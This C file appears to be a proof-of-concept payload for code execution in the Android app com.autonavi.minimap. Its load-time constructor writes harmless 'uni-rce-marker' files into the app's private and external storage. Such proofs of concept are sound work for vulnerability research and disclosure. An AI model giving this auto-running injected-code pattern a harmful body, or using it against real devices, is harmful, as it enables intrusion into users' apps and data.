#include <fcntl.h>
#include <sys/stat.h>
#include <unistd.h>

static void write_marker(const char *path, const char *value, size_t length) {
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0600);
    if (fd >= 0) {
        write(fd, value, length);
        close(fd);
    }
}

__attribute__((constructor)) static void research_init(void) {
    const char value[] = "uni-interface native code execution\n";
    mkdir("/storage/emulated/0/Android/data/com.autonavi.minimap/files", 0700);
    write_marker("/data/data/com.autonavi.minimap/files/uni-rce-marker.txt", value, sizeof(value) - 1);
    write_marker("/storage/emulated/0/Android/data/com.autonavi.minimap/files/uni-rce-marker.txt", value, sizeof(value) - 1);
}
